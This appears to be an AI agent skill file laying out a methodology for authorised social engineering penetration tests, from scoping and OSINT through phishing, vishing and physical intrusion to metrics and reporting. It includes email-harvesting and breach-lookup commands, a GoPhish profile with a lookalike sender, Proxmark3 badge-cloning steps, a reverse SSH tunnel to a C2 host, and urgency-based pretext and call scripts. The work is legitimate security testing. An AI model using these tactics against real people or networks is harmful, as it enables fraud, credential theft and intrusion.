---
name: social-engineering-testing-methodology
description: Social engineering penetration test planning, phishing campaign methodology, vishing/smishing approaches, physical SE tactics, pretext development, metrics and success criteria, SE assessment reporting. Use when planning or executing social engineering assessments.
---

# Social Engineering Testing Methodology

## Purpose

Provide a structured methodology for planning, executing, and reporting social engineering penetration tests. Covers phishing campaigns, vishing (voice phishing), smishing (SMS phishing), physical social engineering, and pretext development. Ensures assessments are conducted ethically with clear success metrics and defensible reporting.

## Prerequisites

- Written authorization and scope document explicitly permitting social engineering testing
- Legal review confirming compliance with local wiretapping/recording laws (especially for vishing)
- Emergency contact list for immediate de-escalation if an employee becomes distressed
- Agreed-upon safe words or abort procedures with the client point of contact
- GoPhish, King Phisher, or similar phishing platform deployed and configured
- Burner phone numbers or VoIP service for vishing/smishing (e.g., Twilio, Google Voice)
- Domain registration for phishing infrastructure (aged domains preferred)
- Email sending infrastructure with SPF/DKIM/DMARC configured

## Core Workflow

### Phase 1 - Engagement Scoping and Rules of Engagement

1. Define target population (all employees, specific departments, executives only)
2. Establish explicitly prohibited actions (no threats of violence, no impersonation of law enforcement)
3. Agree on testing windows and blackout periods
4. Define success criteria and metrics with the client
5. Document escalation procedures and emergency contacts
6. Confirm data handling requirements for captured credentials

```
# Scoping checklist items to confirm in writing:
# - Number of targets and target selection method
# - Phishing: email only, or email + landing page with credential capture
# - Vishing: recording permitted? What caller ID to display?
# - Physical: which facilities? Badge cloning permitted?
# - Smishing: personal devices in scope?
# - Duration of each campaign wave
# - Reporting cadence (real-time alerts for critical findings?)
```

### Phase 2 - OSINT and Target Reconnaissance

1. Harvest email addresses and organizational structure from public sources
2. Identify key personnel, reporting chains, and communication patterns
3. Research company culture, recent events, and internal terminology
4. Map technology stack to craft believable pretexts

```bash
# Email harvesting
theHarvester -d target.com -b all -l 500 -f target_emails

# LinkedIn reconnaissance (manual or with tools)
# Identify naming conventions: first.last@, flast@, firstl@

# Gather metadata from public documents
metagoofil -d target.com -t pdf,doc,xls,ppt -l 100 -o metadata_output

# Check for breached credentials (use ethically, within scope)
# h8mail can check public breach databases
h8mail -t target.com --loose

# Identify mail server configuration
dig mx target.com
dig txt target.com | grep spf
dig txt _dmarc.target.com
```

### Phase 3 - Pretext Development

1. Design pretexts that align with organizational context discovered in OSINT
2. Create multiple pretext variants for different attack vectors
3. Develop supporting materials (fake documents, websites, badges)
4. Rehearse vishing scripts and anticipate target questions

```
# Effective pretext categories:
# - IT/Security: password reset, MFA enrollment, security update
# - HR: benefits enrollment, policy acknowledgment, W2/tax forms
# - Executive: urgent wire transfer, confidential project, board materials
# - Vendor: invoice update, service notification, delivery confirmation
# - Current events: COVID policy update, office relocation, merger info

# Pretext quality checklist:
# [ ] Uses company-specific terminology found during OSINT
# [ ] Has a plausible reason for urgency
# [ ] Includes a believable sender identity
# [ ] Landing page matches company branding (if applicable)
# [ ] Call-to-action is clear and measurable
```

### Phase 4 - Phishing Campaign Execution

1. Configure phishing platform (GoPhish recommended)
2. Set up tracking for opens, clicks, and credential submissions
3. Send campaigns in waves to avoid detection and allow measurement
4. Monitor results in real-time and adjust as needed

```bash
# GoPhish setup and campaign management
# Install and configure GoPhish
cd /opt/gophish && ./gophish

# GoPhish API - create sending profile
curl -k -X POST https://localhost:3333/api/smtp/ \
  -H "Authorization: Bearer API_KEY" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "Campaign SMTP",
    "host": "mail.yourdomain.com:587",
    "from_address": "it-support@lookalike-domain.com",
    "username": "phish@yourdomain.com",
    "password": "SMTP_PASSWORD"
  }'

# Email header analysis for deliverability testing
# Send test emails and check headers for:
# - SPF: Pass
# - DKIM: Pass
# - DMARC: Pass
# - Not flagged by spam filters

# Campaign wave strategy:
# Wave 1: 10% of targets (canary group) - test deliverability
# Wave 2: 40% of targets - main campaign
# Wave 3: 50% of targets - adjusted based on Wave 1-2 results
```

### Phase 5 - Vishing and Smishing Execution

1. Prepare call scripts with branching conversation trees
2. Set up call recording (with legal authorization)
3. Execute calls during business hours, document each attempt
4. For smishing, craft SMS messages with shortened tracking URLs

```bash
# Vishing call documentation template:
# Date/Time | Target Name | Phone Number | Pretext Used | Outcome | Duration | Notes

# VoIP setup for caller ID spoofing (where legally permitted)
# Use Twilio or similar service with verified numbers

# Smishing tracking URL creation
# Use URL shortener with click tracking
# Example: Bitly, custom short domain, or GoPhish landing page

# Vishing script structure:
# 1. Introduction (establish identity and authority)
# 2. Context setting (why you are calling)
# 3. Request (what you need from the target)
# 4. Urgency/pressure (time-limited, boss is waiting)
# 5. Objection handling (prepared responses to pushback)
# 6. Graceful exit (whether successful or not)
```

### Phase 6 - Physical Social Engineering

1. Conduct external reconnaissance of target facilities
2. Attempt tailgating, badge cloning, or unauthorized access
3. Deploy drop devices (USB, Raspberry Pi) if in scope
4. Document all access gained with photographic evidence

```bash
# Badge cloning tools
# Proxmark3 for HID/MIFARE card cloning
proxmark3 /dev/ttyACM0
# In Proxmark3 console:
# lf search         (identify card type)
# lf hid read       (read HID card)
# lf hid clone -r XXXXXXXX  (clone to T5577 card)

# USB drop attack payloads (rubber ducky / bash bunny)
# Example: HID attack that opens reverse shell
# Ensure payload only calls back to authorized C2

# Raspberry Pi drop box configuration
# - Configured for reverse SSH tunnel
# - Connected to target network via ethernet
# - Cellular modem for C2 communication
# autossh -M 0 -o "ServerAliveInterval 30" -R 2222:localhost:22 user@c2server

# Physical SE documentation:
# - Timestamped photos of accessed areas
# - GPS coordinates of entry points used
# - Names/descriptions of anyone who challenged or assisted
# - Inventory of any devices deployed (for later retrieval)
```

### Phase 7 - Metrics Collection and Analysis

1. Aggregate results across all attack vectors
2. Calculate key metrics per department, role, and seniority
3. Compare against industry benchmarks
4. Identify patterns in susceptibility

```
# Key metrics to track:
#
# Phishing Metrics:
# - Email open rate (% who opened the email)
# - Click-through rate (% who clicked the link)
# - Credential submission rate (% who entered credentials)
# - Report rate (% who reported to security/IT)
# - Time to first click (seconds/minutes after delivery)
# - Time to first report (how quickly security was alerted)
#
# Vishing Metrics:
# - Success rate (% who disclosed information)
# - Average call duration before disclosure
# - Objection rate (% who pushed back)
# - Referral-up rate (% who escalated to manager/security)
#
# Physical Metrics:
# - Facilities accessed without authorization
# - Tailgating success rate
# - Challenge rate (% of employees who questioned presence)
# - Time spent inside restricted areas
# - Devices successfully deployed
```

### Phase 8 - Reporting and Remediation

1. Compile findings with evidence (screenshots, recordings, photos)
2. Anonymize individual target data per engagement agreement
3. Provide actionable recommendations prioritized by risk
4. Present findings to both technical and executive audiences

```
# Report structure:
# 1. Executive Summary (1 page, key stats, overall risk rating)
# 2. Engagement Overview (scope, timeline, methodology)
# 3. Attack Narratives (story-based walkthroughs of each vector)
# 4. Statistical Analysis (metrics, charts, department breakdowns)
# 5. Findings and Recommendations (prioritized remediation)
# 6. Benchmark Comparison (vs. industry averages)
# 7. Appendices (detailed logs, anonymized raw data)
#
# Recommendation categories:
# - Security awareness training improvements
# - Technical controls (email filtering, MFA, URL filtering)
# - Policy updates (visitor management, clean desk, badge policy)
# - Process improvements (incident reporting, verification procedures)
```

## Quick Reference

| Item | Detail |
|------|--------|
| Authorization | Written scope document required before any testing |
| Phishing Platform | GoPhish, King Phisher, or Evilginx2 (for AitM) |
| Vishing Tools | Twilio, Google Voice, Asterisk PBX |
| Badge Cloning | Proxmark3 with appropriate card blanks |
| USB Drops | Rubber Ducky, Bash Bunny, O.MG Cable |
| OSINT Tools | theHarvester, Maltego, SpiderFoot, Recon-ng |
| Credential Capture | GoPhish landing pages, Evilginx2 reverse proxy |
| Metrics Benchmark | Industry average phishing click rate: 10-15% |
| Report Rate Target | Healthy organizations report >20% of phishing attempts |
| Campaign Duration | Typically 2-4 weeks per wave |

## Constraints

- Never execute social engineering tests without explicit written authorization
- Never impersonate law enforcement, medical personnel, or emergency services
- Never use real threats of violence, termination, or legal action as pretexts
- Never target individuals known to be in vulnerable states (medical leave, bereavement)
- Comply with all applicable wiretapping and recording consent laws
- Never store captured credentials longer than required for reporting
- Immediately halt testing if a target shows signs of significant distress
- Never use information gathered during SE testing for any purpose outside the engagement
- Ensure all phishing infrastructure is decommissioned after the engagement
- Anonymize individual results unless the client specifically requires identification
